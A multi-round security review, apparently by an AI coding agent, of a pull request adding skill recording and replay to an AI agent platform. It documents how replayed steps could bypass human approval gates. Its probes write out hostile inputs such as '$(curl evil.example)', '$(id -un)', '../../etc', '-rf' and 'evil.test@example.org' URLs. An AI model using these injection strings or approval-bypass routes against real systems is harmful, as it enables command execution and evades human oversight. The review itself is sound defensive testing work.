# Review: PR O, Skill Recorder (cc0f68b..a846b4a)

## VERDICT: BLOCK

Two findings break invariants the brief says must hold: (1) replay decides whether a step
"changes something" from a flag written when the draft was made, and a person's input can
change what the step does; (2) scripture a model wrote is kept as a literal and written
again. Both fixes are small. The rest of the change is sound.

## Findings (most severe first)

### F1 BLOCK: the no-context branch trusts a stored flag, and an input can change the tool's action
- `backend/agent_skills/recorder.py:189` sets `asks_first` once, from the *recorded*
  arguments (`athar.effect`).
- `backend/agent_skills/recorder.py:362` turns any word the person said into an input,
  including the value of an `action` key.
- `backend/agent_skills/replay.py:168` only stops when no approval context is bound *and* a
  stored `asks_first` is true. With no context, `_execute_tool_checked` asks no one
  (`agents/base.py` ~3656-3760).
- Paths that run with a principal but no approval context exist: the WebSocket `task`
  message (`api/main.py` ~12468, principal bound at ~12053), `/api/tasks` and the
  federation route.
- Probe `oprobe/probe1.py`: a run "show the project git log in Lahore" →
  `workspace_git {action: log}`. The step was saved with `effect: read, asks_first: false`
  and `action` became an input. The request "show the project git push in Lahore" replays
  `workspace_git {action: push}`:
  - no context: run, `asked=False`, `replayed=True`;
  - auto context: asked (correct).
- So a step stored as a read runs a change without asking. That is the exact case brief
  item 1 forbids, and it defeats the purpose of `test_no_replay_of_a_change_with_no_one_to_ask`.
- **Fix:**
  - Work out `tool_category` from the *filled* arguments at replay time (`fill` first, then
    decide), and refuse to replay any non-read step when `current_approvals()` is None.
  - Never turn keys that decide the category (`action`, `profile`) into inputs.
- **Test:** the probe above, as a pytest case with no approval context, run through the
  real `BaseAgent._execute_tool_safe`.

### F2 BLOCK: scripture a model wrote is kept in the recipe and SKILL.md, and written again
- `backend/agent_skills/recorder.py:397`: a short argument (≤160 chars, one line) that is
  not in any result and that Amanah does not flag stays a literal.
- Nothing in `recorder.py`, `replay.py` or `docs/skill-recorder.md` checks for Quran or
  hadith text.
- Probe `oprobe/probe3.py`: `workspace_write {content: "إِنَّ مَعَ ٱلْعُسْرِ يُسْرًا"}`
  (written by the model, not fetched) becomes `content = "إِنَّ مَعَ ..."` in the SKILL.md
  step, and replay writes it verbatim with "no model call".
- This breaks brief item 5 and the invariant "Quran and hadith text comes only from the
  source, never from a model or a recording".
- **Fix:** treat a literal that holds Quranic or hadith text (Iqtibas / `muqabala.quoted_runs`)
  as `written`, so the step is not replayable, or as a reference to a source fetch.
- **Test:** the probe above, asserting the step is not replayable and the text is not in
  SKILL.md.

### F3 SHOULD-FIX: inputs go into command strings raw
- `recorder.fill` (`recorder.py:792`) puts a bound value straight into `{"$":"text"}`
  parts.
- A `name` input is bound by `_aligned` to any span of tokens.
- Probe `oprobe/probe2.py`:
  - "count the rows for $(curl evil.example) in data.csv" gives
    `bash {command: "grep -c $(curl evil.example) data.csv"}`, `complete=True`;
  - `../../etc` binds the same way.
- What limits it today: in an attended chat the runtime check (`shell.reads_only` is False
  for these) makes the step ask, the stored flag for `bash` is `irreversible`, and the value
  is the person's own words. Still, an input value can change what a shell command does,
  not only supply data to it.
- **Fix:** check each bound value against its kind (no shell metacharacters, `/`, `..` for
  `name`/`word`), or `shlex.quote` inputs inside command-line tools.

### F4 SHOULD-FIX: the tests never touch the real gate
- The replay tests (`tests/test_skill_recorder.py` ~305-410) use a fake `Agent` whose
  `_execute_tool_safe` calls `needs_approval` itself.
- Nothing runs replay through `BaseAgent._execute_tool_checked`.
- Nothing tests the no-context case with a step stored as a read, or with inputs that
  change category.
- Orchestration mode does not matter here: `athar.replay` runs before Tadbir whatever
  `MIZAN_ORCHESTRATION` is (`agents/base.py:5466-5471`), so tests in `llm` mode do reach
  this code.

### NOTEs
- **N1.** When no one can be asked, `_hand_on` (`replay.py:168-173`) gives the run to the
  model loop with the skill activated. On a no-context path that loop also changes things
  without asking, so "no replay of a change with no one to ask" does not mean the change
  is never made.
- **N2.** `POST /api/skills/recordings` accepts any `device_id` string; it is not checked
  as a device of the caller (the brief leaves pairing to PR M). The draft only names it.
- **N3.** Click labels in a recording are page text. They reach SKILL.md, where `findings()`
  scans them; they are not fenced.
- **N4.** A recorded `http_get` the person allowed once under an Amanah hold is saved as a
  read and replays without asking. The draft does not record that the original run was
  tainted.
- **N5.** Mahw keeps a saved skill made from an erased chat, and the receipt says so
  (`mahw.py` "kept" line). Its `request` and the input examples (the chat's words) stay in
  `skill_drafts.sqlite3` and in SKILL.md. Disclosed, but Mahw's trace search will find
  them.
- **N6.** Satr placeholders in recorded arguments (`[redacted:…]`) would be replayed as
  literals. They fail loudly rather than leak.

## Checked and found sound
- **Attended chats ask before every change.** `approvals.py`: `needs_approval` returns True
  for any non-read while `_ask_first` is set, before `allowed_always`, so an earlier Always
  does not skip it. `_mode_asks` with a project `allow` rule adds `asks_first`.
  - Unattended runs: held, and replay stops (`held_for_approval`).
  - Plan mode: handed to the loop.
  - Category is computed at runtime with the real read-only hint and shell classification.
- **Every step goes through the same gate** (`agent._execute_tool_safe` →
  `_execute_tool_checked`: Izn, harness denials, Wara', protected paths, rules, connector
  policy, Sakk, Katib, Satr). There is no second, shorter path to a tool.
- **The PATCH editor cannot lower asks-first:**
  `found["asks_first"] = effect != "read" or bool(...)` (`drafts.py:232`). `effect` is not
  editable through the API (`extra=forbid` models).
- **A changed SKILL.md is not replayed.** The recipe is pinned to its digest
  (`replay.choose`: user scope, same digest, not held, not shadowed by a project skill).
  A SKILL.md edited or imported later is not replayed, and the recipe lives only in the
  per-owner DB.
- **Ownership:**
  - Store at `private/<sha256(token user)>/skill_drafts.sqlite3`.
  - `katib.replay(owner, run)` is per owner, so another person's run or draft gives 404
    (tested).
  - Ids must be 32 hex characters.
  - Lists are paged (limit ≤ 100).
  - 100 drafts at most.
  - Rate limited by the chat-message limiter.
  - `_OWNER_WRITES` opens only the two prefixes to non-admins.
- **Model prose:** the model writes only name, description and when-to-use. Each is
  Amanah-checked, and a failure or JSON error keeps the prose made without a model. Steps,
  inputs and asks-first are built by code.
- **Outside text:**
  - results are never stored;
  - text copied from a result becomes `from_result`/`withheld` and is not replayable;
  - the SKILL.md held state comes from `loader.held` (findings);
  - results handed to the loop are fenced with `amanah.guard`.
- **Recordings:** `extra="forbid"`, so a typed `value` gets 422 (tested). Bounded at 40
  steps and 300/200-character fields, https gotos, origins through `shahid.origins_from`,
  and `shahid_submit` asks first.
- **Consent:**
  - stateless runs are not recorded (404) and stateless chats are not replayed;
  - `learning: off` runs are flagged in Katib and refused, and the route refuses when the
    caller's learning is off;
  - evaluations are skipped (`_evaluation_only`, stateless).
- **Tests:** no assertion removed, loosened or skipped. The `noqa` comments are
  BLE001/E402 with reasons, as in existing code.

## What I ran
```
$ MIZAN_DATA_DIR=$(mktemp -d) python3 -m pytest -q -p no:cacheprovider tests/test_skill_recorder.py tests/test_mahw.py
39 passed in 17.20s
$ ... tests/test_athar.py tests/test_approval_categories.py tests/test_unattended_approvals.py tests/test_agent_skills.py
78 passed in 11.80s
$ PYTHONPATH=backend:. python3 oprobe/probe1.py
A steps: [{"n": 1, "tool": "workspace_git", "arguments": {"action": {"$": "param", "name": "action"}, ...}, "effect": "read", "asks_first": false, ...}]
ctx None calls [('workspace_git', {'action': 'push', 'workspace_id': 'w1'})] asked [('workspace_git', False)] replayed True
ctx auto calls [('workspace_git', {'action': 'push', 'workspace_id': 'w1'})] asked [('workspace_git', True)] replayed True
$ PYTHONPATH=backend:. python3 oprobe/probe2.py
count the rows for $(curl evil.example) in data.csv -> {'values': {'file': 'data.csv', 'name': '$(curl evil.example)'}, 'complete': True, ...}
   filled: {'command': 'grep -c $(curl evil.example) data.csv'}
$ PYTHONPATH=backend:. python3 oprobe/probe3.py
1. `workspace_write`: path = {file}; content = "إِنَّ مَعَ ٱلْعُسْرِ يُسْرًا" **Asks first:** ...
```
Probes: /tmp/claude-0/-home-user/2b820a89-8809-5fef-a4f0-419dd32047aa/scratchpad/oprobe/probe{1,2,3}.py

**What would change this to ALLOW:** F1 and F2 fixed, each with a regression test.

---

# Re-review of b7cfdb6

## VERDICT: ALLOW (with two SHOULD-FIX items for a follow-up)

Both blocking findings are fixed and I re-checked each with a probe:

- **F1.** The category of each step is now decided from its filled arguments. With no
  approval context, no step that changes something runs.
- **F2.** Model-written scripture is no longer kept.

What remains is one inaccurate claim (the quoting can be escaped, but the step still asks
first) and one usability regression (ordinary Arabic requests cannot be saved, and the
error message says they quote scripture). Neither lets anything run without asking, so
neither blocks.

## F1: fixed
- **Probe 1, re-run.** `action` is now always the recorded literal (`SELECTOR_KEYS`,
  `recorder.py`, `_template`). The step stays `workspace_git {action: log}`. The request
  "…git push…" no longer binds ("push" is an extra word), so nothing ran, with or without
  an approval context.
- **Recipes saved by the old build** are covered by `replay.py` `_category`. It decides
  from the filled arguments with the live gate's own `tool_category`. With no context, the
  read-only hint is treated as False, so a step whose filled arguments make it a change
  stops before it runs.
- **With a context** (any mode), the gate's `needs_approval` decides at run time from the
  real hint and the shell's read-only check. `asking_first(every=)` can only add asking,
  never remove it.
- **No-context paths** (the WebSocket `task` message, `/api/tasks`, federation) are each
  covered by `test_no_path_without_an_approval_context_replays_a_change`, through the real
  `BaseAgent._execute_tool_safe` (only `_dispatch_tool` is stubbed).
- **Unattended runs:** held. **Plan mode:** handed to the loop.
- **Is `SELECTOR_KEYS` a closed list that can miss one?** It is closed, and it misses some
  names (`state`, `type`, `resource`, `command`, `http_method`). Probe 5: a connector
  argument `state: closed` became an input, and the request "…deleted…" filled it as
  `deleted`.
  - This does not change the category. `tool_category` reads parameters only for
    `READ_ACTIONS` (`action`) and `subtask` (`profile`), and both are in the list.
  - For a connector tool the category comes from its current pinned `readOnlyHint`, read
    at replay time. A changed description is held until the person trusts it again (the
    existing connector pinning).
  - So a step not hinted as read still asks first, and with no context it stops.
  - The remaining gap is a connector tool hinted read-only whose argument selects a write.
    The live gate trusts that hint in the same way, so replay is no weaker than a live
    call. NOTE.

## F2: fixed for model-written text
- **Probe 3, re-run.** The step's content is now
  `(Quran or hadith text: quote it from MIZAN's source each time)`, not replayable, and the
  ayah is not in SKILL.md.
- **Probe 4, the detector `recorder.scripture`:**

  | Input | Detected |
  |---|---|
  | Arabic ayah, with and without vowels | yes |
  | Ayah split across two arguments (each half alone) | yes |
  | Hadith with its book, or under a reference | yes |
  | Transliteration ("inna ma'al usri yusra") | no |
  | English translation | no |
  | Urdu translation | no |
  | Hadith without its book | no |

- **What stops the undetected forms.** The new own-words rule: a literal is kept only when
  every word of three letters or more is one the person said (`_said`); otherwise it is
  `written`, not replayed, and rewritten through the model and Sidq.
  - So undetected scripture is kept only when the person typed it in their own request,
    including when they pasted the model's earlier answer back in. It is then their own
    words, written again as they gave them.
  - The stated gap is real, but it is limited to the person's own text. Acceptable.
    NOTE: the docs could say so.
- **Rearranged words.** `_said` checks a set of words, not their order. A model literal
  that rearranges the person's words (changing the meaning) is kept. It is the exact
  literal the original run used, and the person sees it in the draft, so it adds no new
  risk. NOTE.

## New SHOULD-FIX items

### S1: `shlex.quote` inside a quoted string in the recorded command can be escaped
- In `recorder.py` `_fill`, the `text` branch quotes each input, including when the input
  sits inside `"…"` that the recorded command already had.
- `fits()` returns True for the `text` kind (any quoted words the person gave).
- Probe 6:
  - Recorded command `echo "hello world" >> log.txt`.
  - Request `echo "hello world $(id -un)" into log.txt`.
  - Filled command: `echo "'hello world $(id -un)'" >> log.txt`.
  - Run in bash, the file holds `'hello world root'`: the command substitution ran.
  - Backticks behave the same.
- **Why it is not a block:** the step still asks first. `shell.reads_only` is False for
  any `$(`/backtick or redirect, so the category is a change. It is asked in every
  attended mode, held when unattended, and stopped with no context. The approval card
  shows the full command, and the value is the person's own typed text.
- **What is wrong:** the docs' claim ("a value is one word of the command, never more of
  it") is false.
- **Fix:** do not quote inside a quoted span; refuse to make an input inside a quoted
  string of a command tool (mark it `written`), or restrict `text` inputs in command tools
  to the name pattern.
- **Test:** probe 6 as a pytest case.
- **Heredocs and list-form commands:** `_command_tool` covers `shell.COMMAND_LINES`. A
  heredoc body is multi-line, so it becomes `written` (newline rule). I did not find a
  list-form command tool among the command-line tools.

### S2: ordinary Arabic requests cannot be saved, and the reason given is wrong
- `holds_scripture` treats any run of four or more Arabic words read as Arabic as a quoted
  passage.
- Probe 4: 3 of 3 everyday Arabic requests were flagged. Examples:
  - "ارسل التقرير الاسبوعي الى احمد غدا" ("send the weekly report to Ahmad tomorrow")
  - "ابحث عن سعر الذهب اليوم في دبي" ("look up today's gold price in Dubai")
- Urdu requests: 0 of 3 flagged.
- So `from_run` raises 409 `scripture` ("This request quotes the Quran or a hadith…") for
  every Arabic run of that length. A run that could be saved before now cannot, and the
  person is told something untrue.
- **Fix:** use a Quran-specific check (Ruh reader / Iqtibas / Fihris match) for the
  request, keeping the fail-closed Arabic-run rule only for literals (which then become
  `written`, which costs nothing). At least change the message so it does not claim a
  quote.

## NOTEs
- **Link inputs:** the host is kept, but userinfo and a different port pass `fits`.
  - `https://evil.test@example.org/a` and `https://example.org:8443/a` bind and fill
    (probe 5).
  - The request still goes to example.org through `net_guard`, so there is no change of
    host.
  - Compare ports too, and refuse userinfo.
- **Name/word inputs:** newline, Unicode control (U+202E), `/` and `$` are refused
  (`_NAME_VALUE`).
- **File inputs:** absolute paths, `..` and `.` are refused. Symlinks are left to the
  workspace tools' own path guard, as for live calls.
- **Replayable steps are now rarer.** Paths, queries and commands the model chose are
  `written` unless the person said every word. The test request `WEEKLY` gained "in
  reports" for this reason. No assertion was removed or loosened; the only removed line in
  `tests/test_skill_recorder.py` is the old `WEEKLY` request. Such a draft still saves,
  and its run says which steps are written afresh (`fresh` in the reason given to the
  loop).
- **Click/fill labels** are now fenced (`$: page` → `amanah.guard`) and withheld when Amanah
  flags them or they hold scripture.
- **Steps allowed once under an Amanah hold** keep asking first: Katib marks `tainted`, and
  the step gets `asks_first` with `every=True`.
- **Satr placeholders:** a step holding one is `{"$":"secret"}` and is not replayed.

## What I ran
```
$ pytest tests/test_skill_replay_gate.py tests/test_skill_recorder.py tests/test_mahw.py tests/test_athar.py tests/test_approval_categories.py
96 passed in 16.87s
$ pytest tests/test_unattended_approvals.py tests/test_agent_skills.py tests/test_imtihan_ibrah.py
62 passed in 15.61s
probe1: A steps: [... "arguments": {"action": "log", "workspace_id": "w1"} ...] params: []
        ctx None calls [] / ctx auto calls []
probe2: bash command -> {"$": "written"}, not replayable; both hostile requests bind None
probe3: content = (Quran or hadith text: quote it from MIZAN's source each time)
probe4: ayah ar True, translit False, en False, ur False, hadith no book False, hadith book True,
        ordinary ar 1/2/3 True, ordinary ur 1/2/3 False
probe5: https://user:pw@example.org/a and :8443 bind; name with U+202E or /etc/passwd unfit;
        connector `state` closed -> deleted bound
probe6: echo "'hello world $(id -un)'" >> log.txt  -> file holds 'hello world root'; reads_only False
```
Probes: /tmp/claude-0/-home-user/2b820a89-8809-5fef-a4f0-419dd32047aa/scratchpad/oprobe/probe{1..6}.py

# Last look: 0a4984f
## VERDICT: ALLOW

Scope: `git diff b7cfdb6..0a4984f`, probed on an exported copy (`scratchpad/oprobe/tree2`), never in the worktree.

## What I ran
- `pytest tests/test_skill_recorder.py tests/test_skill_replay_gate.py tests/test_mahw.py tests/test_athar.py tests/test_approval_categories.py` with a fresh MIZAN_DATA_DIR in the scratchpad: **143 passed** in 19.4 s.
- Inline probes of `recorder.inert`, `shell.reads_only`, `recorder.reading`, `recorder.fits`/`_same_place`, plus probe7 (from_run with the editions unread).

## 1. S1: replayed values in commands (FIXED)
- `backend/agent_skills/recorder.py:70`: `_SHELL_CHARACTERS` is ``$`'"\;&|<>(){}[]*?!~#``.
- `recorder.py:1112-1130` (`inert`): refuses a leading `-`, both raw and after NFKC (`:1120`). Also refuses Cc/Cf/Zl/Zp/Co/Cs/Cn characters and full-width look-alikes. Probed: refuses `-rf`, `--exec=sh`, `a\nb`, `a b`, `a*b`, `＄(id)`.
- `recorder.py:1131` (`_scan`/`_places`) tracks the quoting. After a backtick, `#`, `$(`, `${`, `$'`, `$"`, `<<`, `<(` or `>(` the place becomes unknown, and an unknown place raises Unfillable.
- In a plain place a value is `shlex.quote`d as one word, so it cannot add an option or a second word.
- `bind` (`recorder.py:1069`) makes a non-inert value in a command unfit.
- `fill` (`:1200`) quotes the whole `_COMPOSED` fields.
- Remaining (NOTE, not a hole). Spaces are allowed in name and text values, and `..` is allowed in text values. Inside a nested `bash -c "…"`, `xargs` or `find -exec`, a value can therefore split into more words. I probed every form `shell.reads_only` sees: `bash -c`, `xargs`, `sort -o`, `find -delete`/`-newer`, `env`, `sudo`, `tar --to-command`, `git --output=` and `grep -f`. All read as non-read, so the step asks first in a chat, is held when unattended, and stops with no approval context. The only form that read as a read was `grep --include=a x f`, which is harmless.
- Program position ("run make" filled with `rm`) is also a NOTE: the category comes from the filled command, so the step asks first.
- An empty value never binds. Name values are capped at 80 characters and text values at 200.

## 2. S2: scripture only on a positive match (FIXED)
- `recorder.py:178` (`reading`) and `:215` (`_matched`): a match names its source, for example "the Quran, 94:6" or "words given as a hadith of Sahih al-Bukhari".
- With the editions unread (probe7):
  - 94:6 and 1:2 read `(None, False)`, so they are unchecked and never kept as a literal.
  - The first words of Ayat al-Kursi still match through the Lughah seeds.
  - 3 of 3 ordinary Arabic requests are no longer refused.
  - An Arabic literal becomes a `word` input (`_unread_words`, `:593`) with the note shown to the person, and the draft saves and replays.
- `drafts.py` `_check_words` applies the same rule to edits, labels and removed examples.
- The tests use real offline Iqtibas editions (`quran_source` fixture, `tests/test_skill_recorder.py:580-589`).
- Recommendation: keep the hadith-by-book-name positive path. Probes found no false positives on ordinary mentions of a book: "my notes on Sahih al-Bukhari", "from Muslim 12" and "Email Bukhari about …" all did not match.

## 3. Link rule (CORRECT, fails closed)
- `recorder.py:1014` (`_same_place`), with `https://example.org/a` recorded:
  - Accepted: a different path, `EXAMPLE.org`, `:443`.
  - Refused: a trailing dot, `:8443`, `user@`, `evil.test@`, `http`, `:abc`, `%2e`, backslash-@.
- With an IDN host recorded, the same name in other letter case is accepted, but its punycode form is refused. That is strict and fail-closed.

## 4. Tests and specs
- The `$(curl …)` assertion changed from a quoted fill to `pytest.raises(Unfillable)`, which is stricter.
- Signatures gained the `quran_source` fixture.
- The frontend spec changed one string and added assertions for the unchecked case.
- No assertion was removed or loosened, and no skip, xfail, noqa or `.only` was added.

## What would flip this to BLOCK
- A value that passes `inert` and makes a filled command read as a read while it writes or runs something else.
- Arabic scripture kept as a literal while the editions are unread.
- A link with userinfo, another port or another scheme accepted as the recorded site.
